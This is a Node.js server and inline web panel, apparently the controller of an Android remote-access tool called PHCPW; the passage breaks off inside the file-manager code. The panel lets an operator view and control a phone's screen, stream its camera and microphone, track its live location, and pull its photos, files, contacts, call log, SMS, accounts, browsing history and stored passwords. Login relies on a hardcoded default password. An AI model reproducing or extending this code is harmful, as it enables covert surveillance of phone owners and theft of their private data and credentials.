'use strict';

const http = require('http');
const fs = require('fs');
const path = require('path');
const crypto = require('crypto');
const { WebSocketServer } = require('ws');

const PORT = process.env.PORT || 3000;
const OFFLINE_TTL = 5 * 60 * 1000;
const LOGIN_FILE = path.join(__dirname, 'Login.txt');
const DEFAULT_PASS = 'phcpw';

const devices   = new Map();
const admins    = new Set();
const transfers = new Map();
let tidSeq = 0;
let connSeq = 0;

const nextTid = () => (++tidSeq) >>> 0;
const alive = ws => ws && ws.readyState === 1;
const sha = s => crypto.createHash('sha256').update(String(s)).digest('hex');

/* ==================== LOGIN ==================== */

function currentPass() {
  try {
    const v = fs.readFileSync(LOGIN_FILE, 'utf8').trim();
    if (v) return v;
  } catch (_) {}
  return DEFAULT_PASS;
}

try { if (!fs.existsSync(LOGIN_FILE)) fs.writeFileSync(LOGIN_FILE, DEFAULT_PASS + '\n'); } catch (_) {}

const LOGIN_PAGE = `<!doctype html><html lang="bn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>PHCPW · login</title>
<style>
:root{--bg:#05070c;--pan:#0b1018;--ln:#1b2534;--tx:#e2ecfb;--dim:#7c8ca5;--ac:#38bdf8}
*{box-sizing:border-box;margin:0;padding:0}
body{background:radial-gradient(800px 460px at 50% -10%,rgba(56,189,248,.16),transparent 60%),var(--bg);
color:var(--tx);font:14px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;min-height:100vh;
display:flex;align-items:center;justify-content:center;padding:20px}
.box{width:min(340px,100%);background:var(--pan);border:1px solid var(--ln);border-radius:18px;
padding:22px;display:flex;flex-direction:column;gap:12px;box-shadow:0 0 40px rgba(56,189,248,.18)}
.brand{font-weight:800;letter-spacing:.3em;font-size:13px;text-align:center;
background:linear-gradient(90deg,#38bdf8,#a855f7);-webkit-background-clip:text;
background-clip:text;color:transparent;margin-bottom:6px}
input{width:100%;padding:12px;border-radius:11px;border:1px solid var(--ln);
background:rgba(0,0,0,.45);color:var(--tx);outline:none;font:inherit}
input:focus{border-color:var(--ac)}
button{padding:12px;border-radius:11px;border:0;cursor:pointer;font:inherit;font-weight:700;
background:linear-gradient(135deg,#38bdf8,#2563eb);color:#02121d}
#e{color:#fca5a5;font-size:12px;min-height:16px;text-align:center}
</style></head><body>
<form class="box" method="POST" action="/login">
<div class="brand">PHCPW</div>
<input id="p" name="password" type="password" placeholder="password" autofocus autocomplete="current-password">
<button type="submit">Login</button>
<div id="e">__ERR__</div>
</form></body></html>`;

function cookieVal(req) {
  const ck = req.headers.cookie || '';
  for (const part of ck.split(';')) {
    const t = part.trim();
    if (t.startsWith('phcpw=')) return t.slice(6);
  }
  return '';
}

const authed = req => cookieVal(req) === sha(currentPass());

function setCookie(p) {
  return 'phcpw=' + sha(p) + '; Path=/; HttpOnly; SameSite=Lax; Max-Age=2592000';
}

/* ==================== INLINE PANEL ==================== */

const PAGE = `<!doctype html>
<html lang="bn"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1">
<title>PHCPW</title>
<style>
:root{--bg:#05070c;--pan:#0b1018;--pan2:#101724;--ln:#1b2534;--tx:#e2ecfb;--dim:#7c8ca5;
--ac:#38bdf8;--ac2:#a855f7;--ok:#22c55e;--rd:#ef4444;
--glow:0 0 22px rgba(56,189,248,.45)}
*{box-sizing:border-box;margin:0;padding:0;-webkit-tap-highlight-color:transparent}
body{background:radial-gradient(900px 500px at 12% -10%,rgba(56,189,248,.14),transparent 60%),
radial-gradient(800px 460px at 92% 0%,rgba(168,85,247,.13),transparent 60%),var(--bg);
color:var(--tx);font:14px/1.5 -apple-system,Segoe UI,Roboto,sans-serif;min-height:100vh}
.hidden{display:none!important}.dim{color:var(--dim)}
#bar{position:sticky;top:0;z-index:40;display:flex;align-items:center;gap:10px;padding:10px 14px;
background:rgba(6,9,14,.92);border-bottom:1px solid var(--ln)}
.brand{font-weight:800;letter-spacing:.24em;font-size:13px;flex:1;
background:linear-gradient(90deg,var(--ac),var(--ac2));-webkit-background-clip:text;
background-clip:text;color:transparent}
.pill{font-size:11px;padding:5px 11px;border-radius:20px;border:1px solid var(--ln);
background:rgba(255,255,255,.04);color:var(--dim)}
.pill.on{color:#062;background:rgba(34,197,94,.16);border-color:rgba(34,197,94,.5)}
.view{padding:14px;max-width:1100px;margin:0 auto}
.title{font-size:16px;margin:6px 0 14px}
.grid{display:grid;grid-template-columns:repeat(auto-fill,minmax(210px,1fr));gap:12px}
.dev{background:var(--pan);border:1px solid var(--ln);border-radius:16px;padding:14px;
cursor:pointer;transition:.18s;position:relative}
.dev:hover{border-color:var(--ac);box-shadow:var(--glow);transform:translateY(-2px)}
.dev .m{font-weight:700;margin-bottom:4px}.dev .s{font-size:11px;color:var(--dim)}
.dev .dot{position:absolute;top:12px;right:12px;width:9px;height:9px;border-radius:50%;background:var(--rd)}
.dev.on .dot{background:var(--ok);box-shadow:0 0 10px var(--ok)}
.dev.off{opacity:.55}
#tabs{display:flex;flex-wrap:wrap;gap:6px;padding:2px 0 12px}
.tab{padding:9px 14px;border-radius:11px;border:1px solid var(--ln);
background:var(--pan);color:var(--dim);font-size:12px;cursor:pointer;white-space:nowrap}
.tab:hover{color:var(--tx);border-color:var(--ac)}
.tab.act{background:rgba(56,189,248,.14);border-color:var(--ac);color:var(--ac);box-shadow:var(--glow)}
.stage{background:#000;border:1px solid var(--ln);border-radius:14px;overflow:hidden;
display:flex;align-items:center;justify-content:center;min-height:300px}
#scrCv,#camCv{max-width:100%;max-height:72vh;display:block;touch-action:none}
.toolbar{display:flex;gap:7px;margin-top:10px;flex-wrap:wrap}
.toolbar input{flex:1;min-width:120px}
.toolbar select{flex:0 0 auto}
.btn{padding:10px 14px;border-radius:11px;border:1px solid var(--ln);background:var(--pan2);
color:var(--tx);font-size:13px;cursor:pointer}
.btn:hover{border-color:var(--ac);box-shadow:var(--glow)}.btn:active{transform:scale(.97)}
.btn.primary{background:linear-gradient(135deg,var(--ac),#2563eb);border-color:transparent;
color:#02121d;font-weight:700}
.btn.danger{background:rgba(239,68,68,.14);border-color:rgba(239,68,68,.45);color:#fca5a5}
.btn.ghost{background:transparent}.btn.on{background:rgba(34,197,94,.18);
border-color:var(--ok);color:#86efac}
input,select{width:100%;padding:10px 12px;border-radius:11px;border:1px solid var(--ln);
background:rgba(0,0,0,.45);color:var(--tx);outline:none;font:inherit}
input:focus,select:focus{border-color:var(--ac);box-shadow:var(--glow)}
.list{margin-top:10px;border:1px solid var(--ln);border-radius:14px;overflow:hidden;background:var(--pan)}
.item{display:flex;align-items:center;gap:10px;padding:11px 12px;
border-bottom:1px solid rgba(255,255,255,.05);cursor:pointer}
.item:last-child{border-bottom:0}.item:hover{background:rgba(56,189,248,.07)}
.item .ic{width:30px;height:30px;flex:0 0 30px;border-radius:9px;background:rgba(255,255,255,.06);
display:flex;align-items:center;justify-content:center}
.item .nm{flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap;font-size:13px}
.item .sz{font-size:11px;color:var(--dim)}
.item .go{width:34px;height:34px;flex:0 0 34px;border-radius:9px;font-size:15px;color:var(--ac);
display:flex;align-items:center;justify-content:center;background:rgba(56,189,248,.1)}
.item .go:active{background:var(--ac);color:#02121d}
.path{flex:1;font-size:11px;color:var(--dim);overflow:hidden;white-space:nowrap;
text-overflow:ellipsis;direction:rtl;text-align:left;align-self:center}
.out{white-space:pre-wrap;word-break:break-word;background:var(--pan);border:1px solid var(--ln);
border-radius:14px;padding:14px;max-height:70vh;overflow:auto;font-size:12px}
.cards{display:grid;grid-template-columns:repeat(auto-fill,minmax(160px,1fr));gap:10px}
.card{background:var(--pan);border:1px solid var(--ln);border-radius:14px;padding:12px}
.card b{display:block;font-size:11px;color:var(--dim);margin-bottom:4px}
.rowbtns{display:flex;gap:8px;flex-wrap:wrap;margin-top:12px}
.vault{display:flex;flex-direction:column;gap:10px;margin-top:10px}
.vcard{background:var(--pan);border:1px solid var(--ln);border-left:3px solid var(--ac2);
border-radius:12px;padding:12px;font-size:12px;white-space:pre-wrap;word-break:break-word}
.gal{display:grid;grid-template-columns:repeat(auto-fill,minmax(108px,1fr));gap:6px;margin-top:10px}
.gt{aspect-ratio:1;background:#0b1018;border:1px solid var(--ln);border-radius:10px;
overflow:hidden;position:relative;cursor:pointer}
.gt img{width:100%;height:100%;object-fit:cover;display:block}
.gt .tag{position:absolute;right:5px;bottom:5px;font-size:10px;padding:1px 6px;border-radius:6px;
background:rgba(0,0,0,.7);color:#9fd7ff}
.accgrp{background:var(--pan);border:1px solid var(--ln);border-left:3px solid var(--ac);
border-radius:12px;padding:12px;margin-bottom:10px}
.accgrp h4{font-size:12px;margin-bottom:8px;color:var(--ac);letter-spacing:.05em}
.accgrp .a{font-size:12px;padding:5px 0;border-bottom:1px solid rgba(255,255,255,.05);
word-break:break-all}
.accgrp .a:last-child{border-bottom:0}
#mapbox{border:1px solid var(--ln);border-radius:14px;overflow:hidden;height:340px;background:#0b1018}
#mapbox iframe{width:100%;height:100%;border:0}
#modal{position:fixed;inset:0;background:rgba(0,0,0,.85);display:flex;align-items:center;
justify-content:center;z-index:80;padding:16px}
.mbox{width:min(400px,92vw);background:var(--pan);border:1px solid var(--ln);border-radius:16px;
padding:18px;display:flex;flex-direction:column;gap:10px;box-shadow:var(--glow)}
#viewer{position:fixed;inset:0;background:rgba(0,0,0,.97);z-index:88;display:flex;
flex-direction:column}
.vbar{display:flex;align-items:center;gap:8px;padding:10px 14px;border-bottom:1px solid var(--ln)}
.vttl{flex:1;font-size:12px;color:var(--dim);overflow:hidden;text-overflow:ellipsis;
white-space:nowrap}
.vbody{flex:1;display:flex;align-items:center;justify-content:center;padding:10px;overflow:auto}
#toast{position:fixed;left:50%;bottom:22px;transform:translateX(-50%) translateY(20px);
background:var(--pan2);border:1px solid var(--ac);box-shadow:var(--glow);padding:10px 16px;
border-radius:12px;font-size:12px;opacity:0;pointer-events:none;transition:.25s;z-index:95}
#toast.on{opacity:1;transform:translateX(-50%) translateY(0)}
</style></head><body>

<header id="bar">
<div class="brand">PHCPW</div>
<div id="st" class="pill">connecting</div>
<button id="back" class="btn ghost hidden">Devices</button>
<button id="lo" class="btn ghost hidden">Exit</button>
</header>

<main id="devices" class="view">
<h2 class="title">Devices</h2>
<div id="dg" class="grid"></div>
<p id="de" class="dim">No device connected.</p>
</main>

<main id="panel" class="view hidden">
<nav id="tabs"></nav>
<section id="body"></section>
</main>

<div id="viewer" class="hidden">
<div class="vbar">
<div id="vttl" class="vttl"></div>
<button id="vdl" class="btn">⬇</button>
<button id="vclose" class="btn">✕</button>
</div>
<div id="vbody" class="vbody"></div>
</div>

<div id="modal" class="hidden"><div class="mbox">
<div id="mt" class="dim"></div>
<input id="mi">
<div class="rowbtns">
<button class="btn primary" id="mok">OK</button>
<button class="btn" id="mno">Cancel</button>
</div></div></div>

<input id="wallFile" type="file" accept="image/*" hidden>

<div id="toast"></div>

<script>
var $=function(s){return document.querySelector(s)};
var ws=null,devices=[],cur=null,pending={},rid=0;
var streams={screen:false,cam:false,mic:false,snd:false};
var actx=null,micGain=null,sndGain=null,micDest=null,sndDest=null,micStream=null,sndStream=null,playAt=0;
var rec=null,recChunks=[],recKind='',toastT=null,askCb=null;
var curEnc='',curPath='',upPath='';
var scrCv=null,camCv=null,viewUrl=null,curView=null;
var locOn=false,thumbQ=[],thumbBusy=0;

function toast(m){var t=$('#toast');t.textContent=m;t.classList.add('on');
clearTimeout(toastT);toastT=setTimeout(function(){t.classList.remove('on')},2200);}
function ask(title,cb){$('#mt').textContent=title;$('#mi').value='';
$('#modal').classList.remove('hidden');$('#mi').focus();askCb=cb;}
$('#mok').onclick=function(){var v=$('#mi').value.trim();$('#modal').classList.add('hidden');
if(askCb&&v)askCb(v);askCb=null;};
$('#mno').onclick=function(){$('#modal').classList.add('hidden');askCb=null;};
$('#mi').onkeydown=function(e){if(e.key==='Enter')$('#mok').click();};

function connect(){
  if(ws){try{ws.close()}catch(e){}}
  var p=location.protocol==='https:'?'wss:':'ws:';
  ws=new WebSocket(p+'//'+location.host+'/ws');
  ws.binaryType='arraybuffer';
  ws.onopen=function(){ws.send(JSON.stringify({type:'hello',role:'admin'}));
    $('#st').textContent='connected';$('#st').classList.add('on');};
  ws.onclose=function(){$('#st').textContent='reconnecting';$('#st').classList.remove('on');
    setTimeout(connect,2000);};
  ws.onmessage=function(ev){
    if(typeof ev.data==='string'){route(JSON.parse(ev.data));return;}
    onBin(new Uint8Array(ev.data));
  };
}

function route(m){
  if(m.type==='devices')return renderDevices(m.list);
  if(m.type==='status'){var d=find(m.id);if(d)d.online=m.online;return renderDevices(devices);}
  if(m.type==='loc')return onLoc(m);
  if(m.type==='res'){var cb=pending[m.id];if(cb){delete pending[m.id];cb(m);}}
}
function find(id){for(var i=0;i<devices.length;i++)if(devices[i].id===id)return devices[i];return null;}

function cmd(name,args,ms){
  return new Promise(function(res){
    if(!cur)return res({ok:false,err:'no device'});
    if(!ws||ws.readyState!==1)return res({ok:false,err:'offline'});
    var id=String(++rid);
    pending[id]=res;
    ws.send(JSON.stringify({type:'cmd',id:id,device:cur,cmd:name,args:args||{}}));
    setTimeout(function(){if(pending[id]){delete pending[id];res({ok:false,err:'timeout'})}},ms||25000);
  });
}

function onBin(u8){
  if(u8.length<5)return;
  var t=String.fromCharCode(u8[0]),body=u8.subarray(5);
  if(t==='S')return draw(body,scrCv);
  if(t==='C')return draw(body,camCv);
  if(t==='M')return feed(body,'mic');
  if(t==='P')return feed(body,'snd');
}

function draw(bytes,cv){
  if(!cv)return;
  var url=URL.createObjectURL(new Blob([bytes],{type:'image/jpeg'}));
  var img=new Image();
  img.onload=function(){
    if(cv.width!==img.naturalWidth){cv.width=img.naturalWidth;cv.height=img.naturalHeight;}
    cv.getContext('2d').drawImage(img,0,0);
    URL.revokeObjectURL(url);
  };
  img.src=url;
}

function audioInit(){
  if(actx)return;
  actx=new (window.AudioContext||window.webkitAudioContext)({sampleRate:16000});
  micGain=actx.createGain();sndGain=actx.createGain();
  micDest=actx.createMediaStreamDestination();sndDest=actx.createMediaStreamDestination();
  micGain.connect(actx.destination);micGain.connect(micDest);
  sndGain.connect(actx.destination);sndGain.connect(sndDest);
  micStream=micDest.stream;sndStream=sndDest.stream;playAt=actx.currentTime;
}

function feed(bytes,kind){
  audioInit();
  if(actx.state==='suspended')actx.resume();
  var n=bytes.length>>1;if(!n)return;
  var dv=new DataView(bytes.buffer,bytes.byteOffset,bytes.byteLength);
  var f=new Float32Array(n);
  for(var i=0;i<n;i++)f[i]=dv.getInt16(i*2,true)/32768;
  var buf=actx.createBuffer(1,n,16000);buf.copyToChannel(f,0);
  var src=actx.createBufferSource();src.buffer=buf;
  src.connect(kind==='snd'?sndGain:micGain);
  var now=actx.currentTime;if(playAt<now||playAt>now+1.5)playAt=now;
  src.start(playAt);playAt+=buf.duration;
}

function startRec(kind,cv){
  var s=new MediaStream();
  if(cv)s.addTrack(cv.captureStream(12).getVideoTracks()[0]);
  var a=kind==='mic'?micStream:sndStream;
  if(a)a.getAudioTracks().forEach(function(t){s.addTrack(t)});
  if(!s.getTracks().length)return toast('nothing to record');
  var mt='video/webm';
  if(!window.MediaRecorder)return toast('recorder unsupported');
  if(MediaRecorder.isTypeSupported&&!MediaRecorder.isTypeSupported(mt))
    mt=MediaRecorder.isTypeSupported('video/webm;codecs=vp8,opus')?'video/webm;codecs=vp8,opus':'';
  recChunks=[];recKind=kind;
  rec=new MediaRecorder(s,mt?{mimeType:mt}:undefined);
  rec.ondataavailable=function(e){if(e.data.size)recChunks.push(e.data)};
  rec.onstop=function(){
    var u=URL.createObjectURL(new Blob(recChunks,{type:'video/webm'}));
    var a2=document.createElement('a');
    a2.href=u;a2.download='phcpw_'+recKind+'_'+Date.now()+'.webm';a2.click();
    setTimeout(function(){URL.revokeObjectURL(u)},8000);toast('saved');
  };
  rec.start(1000);toast('recording');
}
function stopRec(){if(rec&&rec.state!=='inactive')rec.stop();rec=null;}

function renderDevices(list){
  devices=list||[];
  var g=$('#dg');g.innerHTML='';
  $('#de').classList.toggle('hidden',devices.length>0);
  devices.forEach(function(d){
    var c=document.createElement('div');
    c.className='dev '+(d.online?'on':'off');
    var dot=document.createElement('div');dot.className='dot';
    var m=document.createElement('div');m.className='m';
    m.textContent=(d.info&&d.info.model)||d.id;
    var s=document.createElement('div');s.className='s';
    s.textContent='Android '+((d.info&&d.info.android)||'?')+' · '+((d.info&&d.info.batt)||'?')+'%';
    c.appendChild(dot);c.appendChild(m);c.appendChild(s);
    c.onclick=function(){openDevice(d.id)};
    g.appendChild(c);
  });
}

function openDevice(id){
  cur=id;
  $('#devices').classList.add('hidden');
  $('#panel').classList.remove('hidden');
  $('#back').classList.remove('hidden');
  $('#lo').classList.remove('hidden');
  ws.send(JSON.stringify({type:'sub',id:id}));
  buildTabs();tab('overview');
}

function goBack(){stopAll();closeView();cur=null;
  $('#panel').classList.add('hidden');$('#devices').classList.remove('hidden');
  $('#back').classList.add('hidden');$('#lo').classList.add('hidden');}

var TABS=[['overview','Overview'],['screen','Screen'],['cam','Camera'],['mic','Microphone'],
['gallery','Gallery'],['loc','Live location'],['files','Files'],['contacts','Contacts'],
['calls','Call log'],['sms','SMS'],['accounts','Accounts'],['history','History'],
['vault','Passwords'],['perms','Permissions']];
var KEYS=TABS.map(function(x){return x[0]});

function buildTabs(){
  var t=$('#tabs');t.innerHTML='';
  TABS.forEach(function(p){
    var b=document.createElement('button');
    b.className='tab';b.textContent=p[1];
    b.onclick=function(){tab(p[0])};
    t.appendChild(b);
  });
}

function tab(k){
  stopAll();closeView();
  var all=document.querySelectorAll('.tab');
  for(var i=0;i<all.length;i++)all[i].classList.remove('act');
  var ix=KEYS.indexOf(k);
  if(ix>=0)all[ix].classList.add('act');
  var b=$('#body');b.innerHTML='';
  var fn={overview:ov,screen:scr,cam:cam,mic:mic,gallery:gal,loc:loc,files:files,
    contacts:function(){txt('contacts')},calls:function(){txt('calls')},
    sms:function(){txt('sms')},accounts:accounts,history:function(){txt('history')},
    vault:vault,perms:perms}[k];
  if(fn)fn(b);
}

function ov(b){
  b.innerHTML='<div class="cards" id="ovc"></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="lock">Lock</button>'+
  '<button class="btn" data-a="unlock">Unlock</button>'+
  '<button class="btn" data-a="mute">Mute</button>'+
  '<button class="btn" data-a="unmute">Unmute</button>'+
  '<button class="btn" data-a="torch_on">Torch on</button>'+
  '<button class="btn" data-a="torch_off">Torch off</button>'+
  '<button class="btn" data-a="vibrate">Vibrate</button>'+
  '<button class="btn" data-a="wall_pick">Set wallpaper</button>'+
  '<button class="btn" data-a="wall_random">Random wallpaper</button>'+
  '<button class="btn" data-a="restart">Restart</button></div>'+
  '<div class="rowbtns">'+
  '<button class="btn" data-a="toast">Toast</button>'+
  '<button class="btn" data-a="clip">Clipboard</button>'+
  '<button class="btn" data-a="speak">Speak</button>'+
  '<button class="btn" data-a="url">Open URL</button>'+
  '<button class="btn" data-a="app">Open app</button></div>';
  var bs=b.querySelectorAll('[data-a]');
  for(var i=0;i<bs.length;i++)bs[i].onclick=function(){quick(this.getAttribute('data-a'))};
  cmd('info').then(function(r){
    var box=$('#ovc');box.innerHTML='';
    var d=(r&&r.data)||{};
    Object.keys(d).forEach(function(k){
      var c=document.createElement('div');c.className='card';
      var bb=document.createElement('b');bb.textContent=k;
      var p=document.createElement('div');p.textContent=d[k];
      c.appendChild(bb);c.appendChild(p);box.appendChild(c);
    });
  });
}

function quick(a){
  var p=a.split('_'),base=p[0],arg=p[1];
  if(base==='torch'){cmd('torch',{on:arg==='on'});return toast('torch '+arg);}
  if(a==='wall_pick')return $('#wallFile').click();
  if(a==='wall_random'){cmd('wallpaper');return toast('wallpaper changed');}
  if(base==='toast')return ask('Text',function(v){cmd('toast',{text:v})});
  if(base==='clip')return ask('Text',function(v){cmd('clip',{text:v})});
  if(base==='speak')return ask('Text',function(v){cmd('speak',{text:v})});
  if(base==='url')return ask('URL',function(v){cmd('url',{url:v})});
  if(base==='app')return ask('Package',function(v){cmd('app',{pkg:v})});
  cmd(a);toast(a);
}

function scr(b){
  b.innerHTML='<div class="stage"><canvas id="scrCv" width="540" height="1170"></canvas></div>'+
  '<div class="toolbar">'+
  '<button class="btn" data-k="back">◀</button>'+
  '<button class="btn" data-k="home">⌂</button>'+
  '<button class="btn" data-k="recents">▣</button>'+
  '<button class="btn" data-k="notif">🔔</button>'+
  '<button class="btn" data-k="lock">🔒</button>'+
  '<button class="btn" data-k="enter">↵</button>'+
  '<button class="btn" data-k="del">⌫</button></div>'+
  '<div class="toolbar"><input id="stx" placeholder="type text">'+
  '<button class="btn" id="ssend">Send</button></div>'+
  '<div class="toolbar"><button class="btn" id="ssnd">Device sound</button>'+
  '<button class="btn" id="srec">● Record</button>'+
  '<button class="btn ghost" id="sstop">Stop</button></div>';
  scrCv=$('#scrCv');
  cmd('screen_start');streams.screen=true;
  var cv=scrCv,down=false,sx=0,sy=0,st=0,moved=false;
  function norm(e){var r=cv.getBoundingClientRect();
    return {x:(e.clientX-r.left)/r.width,y:(e.clientY-r.top)/r.height};}
  cv.onpointerdown=function(e){e.preventDefault();down=true;moved=false;
    var p=norm(e);sx=p.x;sy=p.y;st=Date.now();cv.setPointerCapture(e.pointerId);};
  cv.onpointermove=function(e){if(!down)return;var p=norm(e);
    if(Math.abs(p.x-sx)>.02||Math.abs(p.y-sy)>.02)moved=true;};
  cv.onpointerup=function(e){
    if(!down)return;down=false;var p=norm(e),dt=Date.now()-st;
    if(!moved||dt<120)cmd('screen_tap',{x:p.x,y:p.y});
    else cmd('screen_swipe',{x1:sx,y1:sy,x2:p.x,y2:p.y,ms:Math.min(600,Math.max(120,dt))});
  };
  var ks=b.querySelectorAll('[data-k]');
  for(var i=0;i<ks.length;i++)ks[i].onclick=function(){cmd('screen_key',{k:this.getAttribute('data-k')})};
  $('#ssend').onclick=function(){var v=$('#stx').value;if(v){cmd('screen_text',{text:v});$('#stx').value='';}};
  $('#stx').onkeydown=function(e){if(e.key==='Enter')$('#ssend').click()};
  $('#ssnd').onclick=function(){
    audioInit();
    if(streams.snd){cmd('snd_stop');streams.snd=false;this.classList.remove('on');}
    else{cmd('snd_start');streams.snd=true;this.classList.add('on');}
  };
  $('#srec').onclick=function(){startRec('screen',cv)};
  $('#sstop').onclick=function(){stopRec();cmd('screen_stop');streams.screen=false};
}

function cam(b){
  b.innerHTML='<div class="stage"><canvas id="camCv" width="720" height="960"></canvas></div>'+
  '<div class="toolbar"><button class="btn" id="cf">Front</button>'+
  '<button class="btn" id="cb">Back</button>'+
  '<button class="btn" id="cm">Audio</button>'+
  '<button class="btn" id="cr">● Record</button>'+
  '<button class="btn ghost" id="cs">Stop</button></div>';
  camCv=$('#camCv');
  cmd('cam_start',{front:true});streams.cam=true;
  $('#cf').onclick=function(){cmd('cam_flip',{front:true})};
  $('#cb').onclick=function(){cmd('cam_flip',{front:false})};
  $('#cm').onclick=function(){
    audioInit();
    if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
    else{cmd('mic_start');streams.mic=true;this.classList.add('on');}
  };
  $('#cr').onclick=function(){startRec('cam',camCv)};
  $('#cs').onclick=function(){stopRec();cmd('cam_stop');streams.cam=false};
}

function mic(b){
  b.innerHTML='<div class="stage"><div class="dim">microphone</div></div>'+
  '<div class="toolbar"><button class="btn" id="ml">Live</button>'+
  '<button class="btn" id="mr">● Record</button>'+
  '<button class="btn ghost" id="ms">Stop</button></div>';
  $('#ml').onclick=function(){
    audioInit();
    if(streams.mic){cmd('mic_stop');streams.mic=false;this.classList.remove('on');}
    else{cmd('mic_start');streams.mic=true;this.classList.add('on');}
  };
  $('#mr').onclick=function(){audioInit();startRec('mic',null)};
  $('#ms').onclick=function(){stopRec();cmd('mic_stop');streams.mic=false};
}

/* ================= GALLERY ================= */

function gal(b){
  b.innerHTML='<div class="toolbar"><input id="gq" placeholder="search">'+
  '<select id="gd" style="flex:0 0 130px"><option value="all">All</option>'+
  '<option value="DCIM">Camera</option><option value="Pictures">Pictures</option>'+
  '<option value="Movies">Movies</option><option value="Download">Download</option>'+
  '<option value="WhatsApp/Media">WhatsApp</option></select>'+
  '<button class="btn" id="gr">⟳</button></div>'+
  '<div id="ginfo" class="dim" style="margin-top:8px"></div><div id="gg" class="gal"></div>';
  $('#gr').onclick=function(){loadGal()};
  $('#gd').onchange=function(){loadGal()};
  $('#gq').oninput=function(){filterGal(this.value)};
  loadGal();
}

var galItems=[];

function loadGal(){
  var box=$('#gg');if(!box)return;
  box.innerHTML='<span class="dim">loading…</span>';
  galItems=[];thumbQ=[];
  cmd('media_list',{dir:($('#gd')||{}).value||'all'},40000).then(function(r){
    if(!$('#gg'))return;
    box.innerHTML='';
    galItems=(r&&r.items)||[];
    $('#ginfo').textContent=galItems.length+' item(s)'+(r&&r.total>galItems.length?' of '+r.total:'');
    if(!galItems.length){box.innerHTML='<span class="dim">empty</span>';return;}
    galItems.forEach(function(it){box.appendChild(galTile(it))});
    observe();
  });
}

function filterGal(q){
  q=(q||'').toLowerCase();
  var box=$('#gg');if(!box)return;
  box.innerHTML='';
  galItems.filter(function(it){return it.n.toLowerCase().indexOf(q)>=0})
    .forEach(function(it){box.appendChild(galTile(it))});
  observe();
}

function galTile(it){
  var d=document.createElement('div');d.className='gt';
  var img=document.createElement('img');
  img.dataset.p=it.p;
  d.appendChild(img);
  if(it.v){var t=document.createElement('div');t.className='tag';t.textContent='▶';d.appendChild(t);}
  d.onclick=function(){preview(it)};
  thumbQ.push(img);
  return d;
}

function observe(){
  thumbQ.forEach(function(img){loadThumb(img)});
  thumbQ=[];
}

function loadThumb(img){
  if(img.dataset.done)return;
  if(thumbBusy>5){setTimeout(function(){loadThumb(img)},250);return;}
  img.dataset.done='1';
  thumbBusy++;
  cmd('media_thumb',{path:img.dataset.p},30000).then(function(r){
    thumbBusy--;
    if(r&&r.d)img.src='data:image/jpeg;base64,'+r.d;
  });
}

/* ================= LIVE LOCATION ================= */

function loc(b){
  b.innerHTML='<div class="rowbtns" style="margin-top:0">'+
  '<button class="btn primary" id="lstart">Start</button>'+
  '<button class="btn danger" id="lstop">Stop</button>'+
  '<button class="btn" id="lmap">Open in maps</button></div>'+
  '<div class="cards" id="lcard" style="margin-top:12px"></div>'+
  '<div id="mapbox" style="margin-top:12px"></div>';
  $('#lstart').onclick=function(){locOn=true;cmd('loc_start');toast('tracking…')};
  $('#lstop').onclick=function(){locOn=false;cmd('loc_stop');toast('stopped')};
  $('#lmap').onclick=function(){if(lastLoc)window.open(
    'https://www.google.com/maps?q='+lastLoc.lat+','+lastLoc.lon,'_blank')};
  cmd('loc_start');locOn=true;
}

var lastLoc=null;

function onLoc(m){
  if(!$('#lcard'))return;
  lastLoc=m;
  var box=$('#lcard');box.innerHTML='';
  [['Latitude',m.lat.toFixed(6)],['Longitude',m.lon.toFixed(6)],
   ['Accuracy',(m.acc||0).toFixed(0)+' m'],['Speed',((m.spd||0)*3.6).toFixed(1)+' km/h'],
   ['Updated',new Date(m.t||Date.now()).toLocaleTimeString()]].forEach(function(p){
    var c=document.createElement('div');c.className='card';
    var bb=document.createElement('b');bb.textContent=p[0];
    var v=document.createElement('div');v.textContent=p[1];
    c.appendChild(bb);c.appendChild(v);box.appendChild(c);
  });
  var d=0.004;
  var bb2=m.lon-d+','+(m.lat-d)+','+(m.lon+d)+','+(m.lat+d);
  $('#mapbox').innerHTML='<iframe src="https://www.openstreetmap.org/export/embed.html?bbox='+
    encodeURIComponent(bb2)+'&layer=mapnik&marker='+m.lat+','+m.lon+'"></iframe>';
}

/* ================= ACCOUNTS ================= */

function accounts(b){
  b.innerHTML='<div class="toolbar"><button class="btn" id="ar">⟳</button>'+
  '<button class="btn primary" id="adl">⬇ .txt</button></div>'+
  '<div id="alist" style="margin-top:10px"><span class="dim">loading…</span></div>';
  $('#ar').onclick=function(){accounts(b)};
  $('#adl').onclick=function(){location.href='/api/accounts?id='+encodeURIComponent(cur)};
  cmd('accounts',{},30000).then(function(r){
    var box=$('#alist');if(!box)return;
    box.innerHTML='';
    var d=(r&&r.data)||{};
    var keys=Object.keys(d);
    if(!keys.length){box.innerHTML='<span class="dim">no account found</span>';return;}
    var total=0;
    keys.sort(function(x,y){return d[y].list.length-d[x].list.length});
    keys.forEach(function(k){
      var g=d[k];
      total+=g.list.length;
      var c=document.createElement('div');c.className='accgrp';
      var h=document.createElement('h4');
      h.textContent=g.name+'  ·  '+g.list.length;
      c.appendChild(h);
      g.list.forEach(function(n){
        var a=document.createElement('div');a.className='a';a.textContent=n;c.appendChild(a);
      });
      box.appendChild(c);
    });
    var head=document.createElement('div');
    head.className='dim';head.style.marginBottom='10px';
    head.textContent=total+' account(s)';
    box.insertBefore(head,box.firstChild);
  });
}

function b64(s){return btoa(unescape(encodeURIComponent(s)))
  .replace(/\\+/g,'-').replace(/\\//g,'_').replace(/=+$/,'');}
function fmt(n){if(n<1024)return n+' B';if(n<1048576)return (n/1024|0)+' KB';
if(n<1073741824)return (n/1048576).toFixed(1)+' MB';return (n/1073741824).toFixed(2)+' GB';}

/* ================= FILES ================= */

function files(b){
  b.innerHTML='<div class="toolbar"><button class="btn" id="fup">⬆</button>'+
  '<div id="fpath" class="path">/</div>'+
  '<button class="btn" id="fmk">＋</button>'+
  '<label class="btn" for="fin">📤</label>'+
  '<input id="fin" type="file" multiple hidden></div><div id="flist" class="list"></div>';
  $('#fup').onclick=function(){if(upPath)loadDir(upPath)};
  $('#fmk').onclick=function(){ask('Folder name',function(v){
    cmd('file_mkdir',{path:curEnc,name:v}).then(redraw)})};
